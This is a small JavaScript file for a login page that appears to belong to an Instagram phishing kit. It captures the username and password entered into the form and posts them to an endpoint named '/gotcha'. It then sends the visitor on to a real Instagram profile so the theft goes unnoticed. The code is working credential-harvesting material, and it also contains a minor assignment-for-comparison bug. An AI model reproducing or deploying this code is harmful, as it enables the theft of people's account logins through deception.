const user = document.getElementById("user")
const pass = document.getElementById("pass")
const but = document.getElementById("but")
const form = document.getElementById("main")
const come = document.getElementById("come")




form.onsubmit = async (e)=>{
    e.preventDefault()
    but.disabled=true

    const formData = new FormData(e.target);
    const data = Object.fromEntries(formData)

    try{
        const res = await fetch("/gotcha", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
    });
    const result = await res.json();
    

    if(result.success === false){
        come.innerText=result.message
        setTimeout(() => {
           window.location.href="/" 
        },5000);
    }else{
        window.location.href="https://instagram.com/bleeqy_z/"
    }
    }catch(err){
        console.log("Error submitting form")
        window.location.href="/"
    }
}

window.onload = ()=>{
    user.focus()
    if(but.disabled = true){
        but.style.border = "none"
        but.style.color ="white"
    }
}

pass.oninput = ()=>{
    if(pass.value.length >= 6){
        but.disabled = false;
    }else{
        but.disabled = true
        but.style.border = "none"
        
    }
}